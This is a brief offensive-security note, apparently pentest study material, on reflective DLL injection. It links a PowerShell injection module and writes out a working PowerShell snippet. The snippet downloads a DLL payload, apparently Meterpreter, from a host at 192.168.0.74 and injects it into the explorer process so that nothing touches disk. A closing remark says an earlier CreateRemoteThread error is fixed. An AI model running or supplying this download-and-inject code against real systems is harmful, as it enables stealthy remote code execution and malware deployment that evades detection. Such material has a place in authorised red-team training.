# Reflective DLL Injection

* To avoid writing DLL into the disk
* Use PowerShell reflective DLL injection code
  * [https://github.com/charnim/Invoke-ReflectivePEInjection.ps1/blob/main/Invoke-ReflectivePEInjection.ps1](https://github.com/charnim/Invoke-ReflectivePEInjection.ps1/blob/main/Invoke-ReflectivePEInjection.ps1)
  * Reflectively load a DLL or EXE into the same process
  * Load DLL or EXE into the remote process

```powershell
$bytes = (New-Object System.Net.WebClient).DownloadData('http://192.168.0.74/met.dll')

$procid = (Get-Process -Name explorer).Id

Import-Module C:\Users\vuln\Downloads\Invoke-ReflectivePEInjection.ps1

Invoke-ReflectivePEInjection -PEBytes $bytes -ProcId $procid
```

~~<mark style="color:red;">**It's not working in my sandbox environment. Create-RemoteThread has error out.**</mark>~~ Fixed
